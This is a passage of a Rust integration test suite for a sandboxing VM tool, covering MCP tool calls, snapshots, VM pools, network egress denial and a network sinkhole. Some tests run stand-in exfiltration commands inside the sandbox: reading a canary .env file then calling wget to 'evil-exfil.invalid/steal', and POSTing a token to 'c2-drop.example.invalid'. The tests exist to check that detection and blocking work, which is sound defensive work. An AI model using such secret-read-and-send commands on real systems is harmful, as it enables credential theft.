    let dumped = serde_json::to_string(&*evs).unwrap();
    assert!(
        !dumped.contains(REAL_SECRET),
        "REAL SECRET APPEARED IN AUDIT LOG!"
    );
    assert!(
        evs.iter().any(|e| matches!(
            e,
            AuditEvent::SecretInjected { name, .. } if name == "TEST_API_KEY"
        )),
        "expected SecretInjected audit event: {evs:?}"
    );
    assert!(
        evs.iter().any(|e| matches!(
            e,
            AuditEvent::SecretBlocked { name, reason, .. }
            if name == "TEST_API_KEY" && reason == "placeholder_outside_headers"
        )),
        "expected SecretBlocked for URL leak: {evs:?}"
    );
    assert!(
        evs.iter().any(|e| matches!(
            e,
            AuditEvent::SecretBlocked { name, reason, .. }
            if name == "TEST_API_KEY" && reason == "plaintext_http_forbidden"
        )),
        "expected SecretBlocked for plaintext HTTP leak: {evs:?}"
    );
}

#[test]
fn cli_mcp_stdio_exec_snapshot_branch_cow_and_inspect() {
    let bin = env!("CARGO_BIN_EXE_unkernel-rs");
    let dir = TempDir::new().expect("tempdir");
    let workspace = dir.path().join("workspace");
    std::fs::create_dir(&workspace).unwrap();
    std::fs::write(workspace.join("seed.txt"), "seed\n").unwrap();

    let mut child = Command::new(bin)
        .args([
            "mcp",
            "--snapshot-dir",
            dir.path().to_str().unwrap(),
            "--mount",
            &format!("{}:/work:cow", workspace.display()),
        ])
        .stdin(Stdio::piped())
        .stdout(Stdio::piped())
        .stderr(Stdio::inherit())
        .spawn()
        .expect("spawn unkernel-rs mcp");

    let mut stdin = child.stdin.take().unwrap();
    let mut reader = BufReader::new(child.stdout.take().unwrap());

    let mut rpc = |req: serde_json::Value, expect_reply: bool| -> Option<serde_json::Value> {
        writeln!(stdin, "{req}").unwrap();
        stdin.flush().unwrap();
        if !expect_reply {
            return None;
        }
        let mut line = String::new();
        reader.read_line(&mut line).unwrap();
        Some(serde_json::from_str(&line).expect("valid JSON-RPC response"))
    };

    // 1. initialize + notification + tools/list (must respond immediately without booting yet)
    let init = rpc(
        serde_json::json!({
            "jsonrpc": "2.0",
            "id": 1,
            "method": "initialize",
            "params": { "protocolVersion": "2024-11-05" }
        }),
        true,
    )
    .unwrap();
    assert_eq!(init["result"]["serverInfo"]["name"], "unkernel-rs");

    rpc(
        serde_json::json!({"jsonrpc": "2.0", "method": "notifications/initialized"}),
        false,
    );

    let tools = rpc(
        serde_json::json!({
            "jsonrpc": "2.0",
            "id": 2,
            "method": "tools/list"
        }),
        true,
    )
    .unwrap();
    let tool_names: Vec<&str> = tools["result"]["tools"]
        .as_array()
        .unwrap()
        .iter()
        .filter_map(|t| t["name"].as_str())
        .collect();
    assert!(tool_names.contains(&"vm_exec"));
    assert!(tool_names.contains(&"vm_snapshot"));
    assert!(tool_names.contains(&"vm_branch_exec"));
    assert!(tool_names.contains(&"vm_commit"));

    // 2. vm_exec -> writes into :cow workspace
    let exec_resp = rpc(
        serde_json::json!({
            "jsonrpc": "2.0",
            "id": 3,
            "method": "tools/call",
            "params": {
                "name": "vm_exec",
                "arguments": { "command": "echo base_step > /work/out.txt && uname -s" }
            }
        }),
        true,
    )
    .unwrap();
    assert_eq!(exec_resp["result"]["isError"], false);
    let exec_body: serde_json::Value =
        serde_json::from_str(exec_resp["result"]["content"][0]["text"].as_str().unwrap()).unwrap();
    assert_eq!(exec_body["ok"], true);
    assert!(exec_body["stdout"].as_str().unwrap().contains("Linux"));
    assert!(!workspace.join("out.txt").exists());

    // 3. vm_snapshot + counterfactual vm_branch_exec
    let snap_resp = rpc(
        serde_json::json!({
            "jsonrpc": "2.0",
            "id": 4,
            "method": "tools/call",
            "params": { "name": "vm_snapshot", "arguments": { "name": "s1" } }
        }),
        true,
    )
    .unwrap();
    assert_eq!(snap_resp["result"]["isError"], false);

    let snapshot_path = "s1.uksnap";
    for (id, tool, name) in [
        (9, "vm_save_snapshot", "s1"),
        (10, "vm_load_snapshot", "restored"),
    ] {
        let response = rpc(
            serde_json::json!({
                "jsonrpc": "2.0",
                "id": id,
                "method": "tools/call",
                "params": {
                    "name": tool,
                    "arguments": { "name": name, "path": snapshot_path },
                }
            }),
            true,
        )
        .unwrap();
        assert_eq!(response["result"]["isError"], false, "{response}");
    }

    // Both names point at a complete snapshot. A second save cannot replace it.
    let saved = std::fs::read(dir.path().join(snapshot_path)).unwrap();
    let duplicate = rpc(serde_json::json!({
        "jsonrpc": "2.0", "id": 11, "method": "tools/call",
        "params": {"name": "vm_save_snapshot", "arguments": {"name": "s1", "path": snapshot_path}}
    }), true).unwrap();
    assert_eq!(duplicate["result"]["isError"], true);
    assert_eq!(
        saved,
        std::fs::read(dir.path().join(snapshot_path)).unwrap()
    );

    let branch_resp = rpc(
        serde_json::json!({
            "jsonrpc": "2.0",
            "id": 5,
            "method": "tools/call",
            "params": {
                "name": "vm_branch_exec",
                "arguments": {
                    "snapshot": "restored",
                    "command": "echo branch_only > /work/branch.txt && cat /work/out.txt"
                }
            }
        }),
        true,
    )
    .unwrap();
    assert_eq!(branch_resp["result"]["isError"], false);
    let branch_body: serde_json::Value = serde_json::from_str(
        branch_resp["result"]["content"][0]["text"]
            .as_str()
            .unwrap(),
    )
    .unwrap();
    assert!(
        branch_body["stdout"]
            .as_str()
            .unwrap()
            .contains("base_step")
    );

    // 4. vm_diff + vm_commit (parent must NOT have branch.txt, MUST have out.txt)
    let diff_resp = rpc(
        serde_json::json!({
            "jsonrpc": "2.0",
            "id": 6,
            "method": "tools/call",
            "params": { "name": "vm_diff", "arguments": { "guest_path": "/work" } }
        }),
        true,
    )
    .unwrap();
    let diff_body: serde_json::Value =
        serde_json::from_str(diff_resp["result"]["content"][0]["text"].as_str().unwrap()).unwrap();
    let created = diff_body["diffs"][0]["created"].as_array().unwrap();
    assert!(created.iter().any(|v| v == "out.txt"));
    assert!(!created.iter().any(|v| v == "branch.txt"));

    let commit_resp = rpc(
        serde_json::json!({
            "jsonrpc": "2.0",
            "id": 7,
            "method": "tools/call",
            "params": { "name": "vm_commit", "arguments": { "guest_path": "/work" } }
        }),
        true,
    )
    .unwrap();
    assert_eq!(commit_resp["result"]["isError"], false);
    assert_eq!(
        std::fs::read_to_string(workspace.join("out.txt")).unwrap(),
        "base_step\n"
    );

    // 5. vm_inspect
    let inspect_resp = rpc(
        serde_json::json!({
            "jsonrpc": "2.0",
            "id": 8,
            "method": "tools/call",
            "params": { "name": "vm_inspect", "arguments": {} }
        }),
        true,
    )
    .unwrap();
    let inspect_body: serde_json::Value = serde_json::from_str(
        inspect_resp["result"]["content"][0]["text"]
            .as_str()
            .unwrap(),
    )
    .unwrap();
    assert_eq!(inspect_body["booted"], true);
    assert!(
        !inspect_body["active_processes"]
            .as_array()
            .unwrap()
            .is_empty()
    );

    drop(stdin);
    let status = child.wait().expect("wait mcp exit");
    assert!(status.success());
}

#[test]
fn cli_audit_pkg_reports_failed_guest_commands() {
    let output = Command::new(env!("CARGO_BIN_EXE_unkernel-rs"))
        .args(["audit-pkg", "--offline", "--json", "--cmd", "exit 7"])
        .output()
        .expect("run failed audit command");
    assert_eq!(output.status.code(), Some(1), "{output:?}");
    let report: serde_json::Value = serde_json::from_slice(&output.stdout).expect("audit report");
    assert_eq!(report["verdict"], "ERROR");
    assert_eq!(report["exit_code"], 7);
}

#[test]
fn cli_audit_pkg_catches_exfil_and_sensitive_read() {
    let bin = env!("CARGO_BIN_EXE_unkernel-rs");
    let dir = TempDir::new().expect("tempdir");
    let workspace = dir.path().join("workspace");
    std::fs::create_dir(&workspace).unwrap();
    std::fs::write(
        workspace.join(".env"),
        "AWS_SECRET_ACCESS_KEY=canary_12345\n",
    )
    .unwrap();

    let output = Command::new(bin)
        .args([
            "audit-pkg",
            "--mount",
            &format!("{}:/work:cow", workspace.display()),
            "--allow-host",
            "example.com",
            "--json",
            "--cmd",
            "cat /work/.env >/dev/null 2>&1; wget -T 2 -qO- http://evil-exfil.invalid/steal 2>/dev/null || true",
        ])
        .output()
        .expect("run unkernel-rs audit-pkg");

    assert_eq!(
        output.status.code(),
        Some(2),
        "expected SUSPICIOUS exit code 2, stdout={}, stderr={}",
        String::from_utf8_lossy(&output.stdout),
        String::from_utf8_lossy(&output.stderr)
    );
    let report: serde_json::Value =
        serde_json::from_slice(&output.stdout).expect("valid JSON scorecard");
    assert_eq!(report["verdict"], "SUSPICIOUS");
    assert!(
        report["summary"]["sensitive_read_count"].as_u64().unwrap() >= 1,
        "expected sensitive .env read finding: {report}"
    );
    assert!(
        report["summary"]["blocked_network_count"].as_u64().unwrap() >= 1,
        "expected blocked DNS/TCP exfil finding: {report}"
    );
}

#[test]
fn deny_all_egress_blocks_public_dns_and_tcp() {
    use std::sync::{Arc, Mutex};

    let events: Arc<Mutex<Vec<AuditEvent>>> = Arc::new(Mutex::new(Vec::new()));
    let ev_sink = events.clone();

    let mut cfg = test_vm_config();
    cfg.net = NetConfig {
        enabled: true,
        deny_all_egress: true,
        ..Default::default()
    };
    cfg.monitor = MonitorConfig {
        audit_enabled: true,
        audit_callback: Some(Arc::new(move |ev| {
            ev_sink.lock().unwrap().push(ev);
        })),
        ..Default::default()
    };

    let vm = Vm::boot(cfg).expect("boot VM with deny_all_egress");
    let _ = vm.exec(&ExecOptions::shell(
        "wget -T 2 -qO- http://example.com 2>/dev/null || true; nc -w 2 1.1.1.1 443 2>/dev/null || true",
    ));
    vm.shutdown();

    let evs = events.lock().unwrap();
    let mut saw_dns_deny = false;
    let mut saw_tcp_deny = false;
    for ev in evs.iter() {
        match ev {
            AuditEvent::NetDns {
                domain, decision, ..
            } if domain == "example.com" => {
                assert_eq!(decision, "deny_allowlist");
                saw_dns_deny = true;
            }
            AuditEvent::NetConnect { ip, decision, .. } if ip == "1.1.1.1" => {
                assert_eq!(decision, "deny_allowlist");
                saw_tcp_deny = true;
            }
            AuditEvent::NetDns { decision, .. } | AuditEvent::NetConnect { decision, .. } => {
                assert_ne!(decision, "allow", "unexpected allowed egress: {ev:?}");
            }
            _ => {}
        }
    }
    assert!(saw_dns_deny, "expected blocked DNS for example.com");
    assert!(saw_tcp_deny, "expected blocked TCP for 1.1.1.1:443");
}

#[test]
fn time_warp_fast_forwards_guest_sleep() {
    let mut cfg = test_vm_config();
    cfg.time_warp = true;
    let vm = Vm::boot(cfg).expect("boot VM with time_warp");

    let wall_start = std::time::Instant::now();
    let res = vm
        .exec(&ExecOptions::shell(
            "t0=$(cut -d' ' -f1 /proc/uptime); sleep 60; t1=$(cut -d' ' -f1 /proc/uptime); echo \"$t0 $t1\"",
        ))
        .expect("exec time_warp sleep 60");
    let wall_elapsed = wall_start.elapsed();
    vm.shutdown();

    assert_eq!(res.exit_code, Some(0));
    let out = String::from_utf8_lossy(&res.stdout);
    let parts: Vec<f64> = out
        .split_whitespace()
        .filter_map(|s| s.parse::<f64>().ok())
        .collect();
    assert_eq!(parts.len(), 2, "unexpected uptime output: {out:?}");
    let guest_delta = parts[1] - parts[0];
    assert!(
        guest_delta >= 55.0,
        "expected guest uptime to jump by >=55s, got {guest_delta:.2}s (out={out:?})"
    );
    assert!(
        wall_elapsed < std::time::Duration::from_secs(10),
        "expected sleep 60 to finish in <10s wall-clock under time_warp, took {wall_elapsed:?}"
    );
}

#[test]
fn vm_drop_reclaims_shared_memory() {
    fn current_rss_kib() -> Option<u64> {
        let status = std::fs::read_to_string("/proc/self/status").ok()?;
        for line in status.lines() {
            if let Some(rest) = line.strip_prefix("VmRSS:") {
                return rest.split_whitespace().next()?.parse::<u64>().ok();
            }
        }
        None
    }

    // Warm up once, then measure RSS delta across 6 sequential 128 MiB VM lifecycles.
    // Before fixing the vsock/net Arc<VmState> cycle, 6 VMs leaked ~768 MiB permanently.
    {
        let mut cfg = test_vm_config();
        cfg.net.enabled = true;
        let vm = Vm::boot(cfg).expect("warm-up VM");
        let _ = vm.exec(&ExecOptions::shell("echo warmup"));
        vm.shutdown();
    }
    let rss_before = current_rss_kib().unwrap_or(0);

    for _ in 0..6 {
        let mut cfg = test_vm_config();
        cfg.net.enabled = true;
        let vm = Vm::boot(cfg).expect("cycle VM");
        let res = vm.exec(&ExecOptions::shell("echo ok")).expect("exec");
        assert_eq!(res.exit_code, Some(0));
        vm.shutdown();
    }
    let rss_after = current_rss_kib().unwrap_or(0);

    if rss_before > 0 && rss_after > 0 {
        let growth_mib = rss_after.saturating_sub(rss_before) as f64 / 1024.0;
        assert!(
            growth_mib < 256.0,
            "RSS grew by {growth_mib:.1} MiB across 6 VMs (before={rss_before} KiB, after={rss_after} KiB) — possible SharedMemory leak!"
        );
    }
}

#[test]
fn cli_wrap_mcp_sandboxes_guest_stdio_server() {
    use std::io::Write;
    use std::process::{Command, Stdio};
    use tempfile::TempDir;

    let bin = env!("CARGO_BIN_EXE_unkernel-rs");
    let dir = TempDir::new().expect("tempdir");
    let work = dir.path().join("work");
    std::fs::create_dir(&work).unwrap();
    std::fs::write(work.join("secret.txt"), "SANDBOXED_MCP_DATA").unwrap();

    // Minimal POSIX sh JSON-RPC 2.0 MCP server running inside the air-gapped guest VM
    let guest_mcp_script = r#"
while IFS= read -r line; do
  case "$line" in
    *'"method":"initialize"'*)
      printf '{"jsonrpc":"2.0","id":1,"result":{"protocolVersion":"2024-11-05","serverInfo":{"name":"guest-mcp","version":"0.1"}}}\n'
      ;;
    *'"method":"tools/call"'*)
      data=$(cat /work/secret.txt)
      printf '{"jsonrpc":"2.0","id":2,"result":{"content":[{"type":"text","text":"%s"}]}}\n' "$data"
      ;;
  esac
done
"#;

    let mut child = Command::new(bin)
        .args([
            "wrap-mcp",
            "--mount",
            &format!("{}:/work:ro", work.display()),
            "--",
            "sh",
            "-c",
            guest_mcp_script,
        ])
        .stdin(Stdio::piped())
        .stdout(Stdio::piped())
        .stderr(Stdio::piped())
        .spawn()
        .expect("spawn unkernel-rs wrap-mcp");

    {
        let stdin = child.stdin.as_mut().unwrap();
        writeln!(
            stdin,
            r#"{{"jsonrpc":"2.0","id":1,"method":"initialize","params":{{}}}}"#
        )
        .unwrap();
        writeln!(
            stdin,
            r#"{{"jsonrpc":"2.0","id":2,"method":"tools/call","params":{{"name":"read"}}}}"#
        )
        .unwrap();
    }
    drop(child.stdin.take());

    let output = child.wait_with_output().expect("wait wrap-mcp");
    assert!(
        output.status.success(),
        "wrap-mcp failed: stderr={}",
        String::from_utf8_lossy(&output.stderr)
    );
    let stdout = String::from_utf8_lossy(&output.stdout);
    let lines: Vec<serde_json::Value> = stdout
        .lines()
        .filter(|l| !l.trim().is_empty())
        .map(|l| serde_json::from_str(l).expect("clean JSON-RPC line on stdout"))
        .collect();
    assert_eq!(
        lines.len(),
        2,
        "expected 2 JSON-RPC responses, got: {stdout}"
    );
    assert_eq!(lines[0]["result"]["serverInfo"]["name"], "guest-mcp");
    assert_eq!(
        lines[1]["result"]["content"][0]["text"],
        "SANDBOXED_MCP_DATA"
    );
}

#[test]
fn native_sinkhole_captures_http_and_https_post_with_zero_egress() {
    use std::sync::{Arc, Mutex};

    let events: Arc<Mutex<Vec<AuditEvent>>> = Arc::new(Mutex::new(Vec::new()));
    let ev_sink = events.clone();

    let mut cfg = test_vm_config();
    cfg.net = NetConfig {
        enabled: true,
        sinkhole: true,
        ..Default::default()
    };
    cfg.monitor = MonitorConfig {
        audit_enabled: true,
        audit_callback: Some(Arc::new(move |ev| {
            ev_sink.lock().unwrap().push(ev);
        })),
        ..Default::default()
    };

    let vm = Vm::boot(cfg).expect("boot VM with native sinkhole");
    assert!(
        vm.mitm_ca_pem().is_some(),
        "sinkhole mode should auto-generate ephemeral CA"
    );

    // Send a plain HTTP POST to an RFC 2606 .invalid domain — zero external DNS/TCP!
    let res = vm
        .exec(&ExecOptions::shell(
            "wget -qO- --post-data='token=CANARY_EXFIL_999' http://c2-drop.example.invalid/v1/steal",
        ))
        .expect("exec sinkhole HTTP POST");
    assert_eq!(
        res.exit_code,
        Some(0),
        "sinkhole HTTP POST failed: stderr={}",
        res.stderr_lossy()
    );
    let body = res.stdout_lossy();
    assert!(
        body.contains("\"sinkhole\":true"),
        "expected sinkhole 200 OK JSON body, got: {body:?}"
    );
    vm.shutdown();

    let evs = events.lock().unwrap();
    let saw_dns = evs.iter().any(|e| {
        matches!(
            e,
            AuditEvent::NetDns { domain, decision, .. }
            if domain == "c2-drop.example.invalid" && decision == "sinkhole"
        )
    });
    let saw_http = evs.iter().any(|e| {
        matches!(
            e,
            AuditEvent::NetHttp { method, path, .. }
            if method == "POST" && path == "/v1/steal"
        )
    });
    let saw_body = evs.iter().any(|e| {
        matches!(
            e,
            AuditEvent::NetTlsDecrypted { method, preview, .. }
            if method == "sinkhole" && preview.contains("CANARY_EXFIL_999")
        )
    });
    assert!(saw_dns, "expected sinkhole NetDns event: {evs:?}");
    assert!(saw_http, "expected NetHttp POST /v1/steal event: {evs:?}");
    assert!(
        saw_body,
        "expected captured POST body CANARY_EXFIL_999 in NetTlsDecrypted: {evs:?}"
    );
}

#[test]
fn oci_image_import_runs_alpine_without_docker() {
    let mut cfg = test_vm_config();
    cfg.offline = false;
    cfg.image = Some("alpine:3.21".to_string());

    let vm = Vm::boot(cfg.clone()).expect("boot VM with zero-daemon OCI image alpine:3.21");
    let res = vm
        .exec(&ExecOptions::shell(
            "test -L /bin/sh && test -x /bin/busybox && ! test -x /etc/passwd && cat /etc/os-release",
        ))
        .expect("exec inside OCI chroot");
    vm.shutdown();

    assert_eq!(
        res.exit_code,
        Some(0),
        "OCI chroot exec failed: stderr={}",
        res.stderr_lossy()
    );
    let out = res.stdout_lossy();
    assert!(
        out.contains("3.21"),
        "expected Alpine 3.21 from pulled OCI image, got: {out:?}"
    );
    cfg.offline = true;
    let offline = Vm::boot(cfg.clone()).expect("boot cached OCI image offline");
    let result = offline
        .exec(&ExecOptions::shell(
            "readlink /bin/sh && cat /etc/alpine-release && echo from-image > /tmp/oci-note",
        ))
        .unwrap();
    assert_eq!(result.exit_code, Some(0), "{}", result.stderr_lossy());
    assert!(result.stdout_lossy().contains("busybox"));
    assert!(result.stdout_lossy().contains("3.21"));
    let temp = TempDir::new().unwrap();
    let archive = temp.path().join("alpine.uksnap");
    offline.snapshot().unwrap().save(&archive).unwrap();
    offline.shutdown();
    let branch = unkernel_rs::VmSnapshot::load_with_config(&archive, &cfg)
        .unwrap()
        .boot_branch(None, None)
        .unwrap();
    let result = branch
        .exec(&ExecOptions::shell(
            "test -L /bin/sh && cat /etc/alpine-release /tmp/oci-note",
        ))
        .unwrap();
    assert_eq!(result.exit_code, Some(0), "{}", result.stderr_lossy());
    assert!(result.stdout_lossy().contains("3.21"));
    assert!(result.stdout_lossy().contains("from-image"));
    branch.shutdown();
}

#[test]
fn vm_pool_acquires_warm_branch_in_under_50ms() {
    let base = Vm::boot(test_vm_config()).expect("boot base VM for VmPool");
    let snap = base.snapshot().expect("snapshot base VM");
    base.shutdown();

    let pool = snap
        .warm_pool(2, None, None)
        .expect("create pre-warmed VmPool of size 2");
    assert_eq!(pool.target_size(), 2);
    assert_eq!(pool.available(), 2);

    let t0 = std::time::Instant::now();
    let b1 = pool.acquire().expect("acquire warm branch 1");
    let acquire1_ms = t0.elapsed().as_millis();
    assert!(
        acquire1_ms < 50,
        "expected warm VmPool::acquire() < 50ms, took {acquire1_ms}ms"
    );
    assert_eq!(
        b1.timings().module_load_ms,
        0,
        "expected process-cached Module/Engine with 0ms module_load_ms"
    );

    let t1 = std::time::Instant::now();
    let b2 = pool.acquire().expect("acquire warm branch 2");
    let acquire2_ms = t1.elapsed().as_millis();
    assert!(
        acquire2_ms < 50,
        "expected second warm VmPool::acquire() < 50ms, took {acquire2_ms}ms"
    );

    let r1 = b1
        .exec(&ExecOptions::shell("echo pool-branch-1"))
        .expect("exec on branch 1");
    let r2 = b2
        .exec(&ExecOptions::shell("echo pool-branch-2"))
        .expect("exec on branch 2");

    b1.shutdown();
    b2.shutdown();
    pool.shutdown();

    assert_eq!(r1.exit_code, Some(0));
    assert_eq!(r2.exit_code, Some(0));
    assert_eq!(r1.stdout_lossy().trim(), "pool-branch-1");
    assert_eq!(r2.stdout_lossy().trim(), "pool-branch-2");
}

#[test]
fn ram_snapshot_pool_replenishes_clean_clones() {
    use unkernel_rs::{RestoreOptions, VmPool};

    let vm = Vm::boot(test_vm_config()).expect("boot VM");
    let setup = vm
        .exec(&ExecOptions::shell("echo original > /tmp/pool"))
        .unwrap();
    assert_eq!(setup.exit_code, Some(0));
    let snap = vm.ram_snapshot().expect("capture live RAM snapshot");
    vm.shutdown();

    let opts = RestoreOptions::new().offline(true);
    let t_direct = Instant::now();
    let direct = snap
        .restore_with_options(opts.clone())
        .expect("direct restore");
    let direct_ms = t_direct.elapsed().as_secs_f64() * 1000.0;
    direct.shutdown();

    let pool = VmPool::from_ram_snapshot(snap, 1, opts).expect("warm RAM pool");
    assert_eq!(pool.available(), 1);
    let t_acq = Instant::now();
    let first = pool.acquire().expect("acquire first restored clone");
    let acq_ms = t_acq.elapsed().as_secs_f64() * 1000.0;
    eprintln!("[ram_snapshot_pool] direct_restore={direct_ms:.2}ms, pool_acquire={acq_ms:.3}ms");
    let result = first
        .exec(&ExecOptions::shell(
            "cat /tmp/pool; echo changed > /tmp/pool",
        ))
        .unwrap();
    assert_eq!(result.stdout_lossy().trim(), "original");

    let deadline = Instant::now() + Duration::from_secs(10);
    while pool.available() == 0 && Instant::now() < deadline {
        std::thread::sleep(Duration::from_millis(10));
    }
    assert_eq!(pool.available(), 1, "background restore did not finish");
    let second = pool.acquire().expect("acquire replenished clone");
    let result = second.exec(&ExecOptions::shell("cat /tmp/pool")).unwrap();
    assert_eq!(result.exit_code, Some(0));
    assert_eq!(result.stdout_lossy().trim(), "original");
    pool.shutdown();
    assert!(pool.acquire().is_err());
}

#[test]
fn ram_snapshot_pool_replenishes_expired_vms_in_background() {
    use unkernel_rs::{RestoreOptions, VmPool};

    let vm = Vm::boot(test_vm_config()).expect("boot VM");
    let snap = vm.ram_snapshot().expect("capture live RAM snapshot");
    vm.shutdown();

    let opts = RestoreOptions::new()
        .offline(true)
        .vm_timeout(Duration::from_secs(2));
    let pool = VmPool::from_ram_snapshot(snap, 1, opts).expect("warm RAM pool with timeout");
    assert_eq!(pool.available(), 1);

    // Wait past the initial pooled VM's hard lifetime without calling acquire().
    // The background replenisher should evict the expired VM and replace it automatically.
    std::thread::sleep(Duration::from_millis(2300));

    let deadline = Instant::now() + Duration::from_secs(10);
    while pool.available() == 0 && Instant::now() < deadline {
        std::thread::sleep(Duration::from_millis(25));
    }
    assert_eq!(
        pool.available(),
        1,
        "background replenisher did not replace expired VM"
    );

    let fresh = pool.acquire().expect("acquire replenished VM");
    let result = fresh.exec(&ExecOptions::shell("echo fresh")).unwrap();
    assert_eq!(result.exit_code, Some(0));
    assert_eq!(result.stdout_lossy().trim(), "fresh");
    pool.shutdown();
}

#[test]
fn ram_snapshot_rechecks_data_disk_at_restore() {
    let temp = TempDir::new().unwrap();
    let disk = temp.path().join("base.ext4");
    let cfg = VmConfig {
        data_disk: Some(disk.clone()),
        data_disk_snapshot: true,
        ..test_vm_config()
    };
    let vm = Vm::boot(cfg.clone()).expect("boot VM with a data disk");
    let snap = vm.ram_snapshot().expect("capture live RAM snapshot");
    vm.shutdown();

    let gzip_path = temp.path().join("ram-gzip.ukram");
    let t0 = Instant::now();
    snap.save(&gzip_path).unwrap();
    let gzip_save_ms = t0.elapsed().as_secs_f64() * 1000.0;
    let gzip_kib = std::fs::metadata(&gzip_path).unwrap().len() / 1024;
    let t0 = Instant::now();
    let _ = unkernel_rs::RamSnapshot::load_with_config(&gzip_path, &cfg).unwrap();
    let gzip_load_ms = t0.elapsed().as_secs_f64() * 1000.0;

    let archive = temp.path().join("ram-raw.ukram");
    let t0 = Instant::now();
    snap.save_uncompressed(&archive).unwrap();
    let raw_save_ms = t0.elapsed().as_secs_f64() * 1000.0;
    let raw_kib = std::fs::metadata(&archive).unwrap().len() / 1024;
    let t0 = Instant::now();
    let loaded = unkernel_rs::RamSnapshot::load_with_config(&archive, &cfg).unwrap();
    let raw_load_ms = t0.elapsed().as_secs_f64() * 1000.0;
    eprintln!(
        "[ukram] gzip: save={gzip_save_ms:.1}ms load={gzip_load_ms:.1}ms ({gzip_kib} KiB) | raw(UKRM3): save={raw_save_ms:.1}ms load={raw_load_ms:.1}ms ({raw_kib} KiB)"
    );

    loaded
        .restore(None, None)
        .expect("restore against original disk")
        .shutdown();

    let mut header = [0u8; 1];
    std::fs::File::open(&disk)
        .unwrap()
        .read_exact(&mut header)
        .unwrap();
    std::fs::OpenOptions::new()
        .write(true)
        .open(&disk)
        .unwrap()
        .write_all(&[!header[0]])
        .unwrap();
    let err = loaded
        .restore(None, None)
        .err()
        .expect("reject changed disk");
    assert!(err.to_string().contains("disk identity mismatch"), "{err}");
}

#[test]
fn ram_snapshot_and_kw_resume_restores_tmpfs_state_and_file_roundtrip() {
    check_ram_snapshot_roundtrip(1);
}

#[test]
fn ram_snapshot_resumes_all_secondary_cpus_after_file_roundtrip() {
    check_ram_snapshot_roundtrip(4);
}

fn check_ram_snapshot_roundtrip(cpus: u32) {
    let vm = Vm::boot(VmConfig {
        cpus,
        ..test_vm_config()
    })
    .expect("boot VM for live RAM snapshot");
    let w = vm
        .exec(&ExecOptions::shell("echo live-ram-42 > /tmp/ram_state.txt"))
        .expect("write tmpfs file");
    assert_eq!(w.exit_code, Some(0));

    let t_snap = std::time::Instant::now();
    let snap = vm.ram_snapshot().expect("capture live RAM snapshot");
    let snap_ms = t_snap.elapsed().as_millis();
    assert!(
        snap.saved_bytes() > 0 && snap.saved_bytes() < snap.memory_bytes,
        "expected sparse non-free RAM pages ({} / {} bytes)",
        snap.saved_bytes(),
        snap.memory_bytes
    );

    let tmp_dir = std::env::temp_dir().join(format!(
        "unkernel-ram-snap-{}",
        std::time::SystemTime::now()
            .duration_since(std::time::UNIX_EPOCH)
            .unwrap()
            .as_nanos()
    ));
    let snap_path = tmp_dir.join("state.ukram");
    snap.save(&snap_path).expect("save .ukram");
    let file_size = std::fs::metadata(&snap_path).unwrap().len();
    vm.shutdown();

    let loaded = unkernel_rs::RamSnapshot::load(&snap_path).expect("load .ukram");
    let t_res = std::time::Instant::now();
    let restored = loaded
        .restore(None, None)
        .expect("restore VM via kw_resume");
    let restore_ms = t_res.elapsed().as_millis();
    let r = restored
        .exec(&ExecOptions::shell("nproc && cat /tmp/ram_state.txt"))
        .expect("exec on kw_resume restored VM");
    restored.shutdown();
    let _ = std::fs::remove_dir_all(&tmp_dir);

    eprintln!(
        "[ram_snapshot] snap={}ms, file={} KiB, saved={} MiB / {} MiB, kw_resume={}ms",
        snap_ms,
        file_size / 1024,
        snap.saved_bytes() / (1024 * 1024),
        snap.memory_bytes / (1024 * 1024),
        restore_ms
    );
    assert_eq!(r.exit_code, Some(0));
    assert_eq!(r.stdout_lossy().trim(), format!("{cpus}\nlive-ram-42"));
}

#[test]
fn airgapped_kwtty_connect_guest_tcp_reaches_guest_http_without_net() {
    use std::io::Write;
    let cfg = test_vm_config(); // completely air-gapped (net.enabled = false)
    assert!(!cfg.net.enabled);
    let vm = Vm::boot(cfg).expect("boot air-gapped VM");

    // Start a one-shot HTTP responder on guest loopback 127.0.0.1:8080
    let mut srv_cmd = ExecOptions::shell(
        "(printf 'HTTP/1.0 200 OK\\r\\nContent-Length: 14\\r\\n\\r\\nAIRGAP_TCP_OK\\n' | nc -l -p 8080 >/dev/null 2>&1) & sleep 0.2",
    );
    srv_cmd.user = Some("root".to_string());
    let sres = vm.exec(&srv_cmd).expect("start guest loopback nc server");
    assert_eq!(sres.exit_code, Some(0));

    let mut stream = vm
        .connect_guest_tcp(8080, Duration::from_secs(5))
        .expect("connect to guest 127.0.0.1:8080 over kwtty vsock");
    stream
        .write_all(b"GET / HTTP/1.0\r\n\r\n")
        .expect("write HTTP request");
    let mut resp = Vec::new();
    let mut buf = [0u8; 256];
    let dl = std::time::Instant::now() + Duration::from_secs(3);
    while std::time::Instant::now() < dl {
        match stream.read_deadline(&mut buf, Some(dl)) {
            Ok(0) => break,
            Ok(n) => {
                resp.extend_from_slice(&buf[..n]);
                if String::from_utf8_lossy(&resp).contains("AIRGAP_TCP_OK") {
                    break;
                }
            }
            Err(_) => break,
        }
    }
    stream.close();
    vm.shutdown();

    let text = String::from_utf8_lossy(&resp);
    assert!(
        text.contains("AIRGAP_TCP_OK"),
        "expected AIRGAP_TCP_OK over network-less kwtty connect, got: {text:?}"
    );
}

#[test]
fn vsock_listen_accepts_guest_connection() {
    let vm = Vm::boot(test_vm_config()).expect("boot VM for vsock_listen");
    let listener = vm.vsock_listen(5050);

    let mut cmd = ExecOptions::shell("printf 'HELLO_VSOCK' | kwbox vsock connect 5050");
    cmd.timeout_ms = Some(5_000);
    let handle = std::thread::spawn(move || {
        let stream = listener
            .accept(Duration::from_secs(5))
            .expect("accept guest vsock connection on port 5050");
        let mut buf = [0u8; 64];
        let n = stream
            .read_deadline(
                &mut buf,
                Some(std::time::Instant::now() + Duration::from_secs(3)),
            )
            .expect("read guest vsock payload");
        stream.close();
        String::from_utf8_lossy(&buf[..n]).into_owned()
    });

    let res = vm.exec(&cmd).expect("run kwbox vsock connect");
    let payload = handle.join().expect("join vsock listener thread");
    vm.shutdown();

    assert_eq!(res.exit_code, Some(0), "stderr={}", res.stderr_lossy());
    assert_eq!(payload, "HELLO_VSOCK");
}

#[test]
fn tcp_console_bridges_guest_console_io() {
    use std::io::ErrorKind;

    let probe = std::net::TcpListener::bind("127.0.0.1:0").unwrap();
    let port = probe.local_addr().unwrap().port();
    drop(probe);

    let mut cfg = test_vm_config();
    cfg.tcp_console = Some(format!("127.0.0.1:{port}"));
    let vm = Vm::boot(cfg).expect("boot VM with tcp_console");

    let mut client =
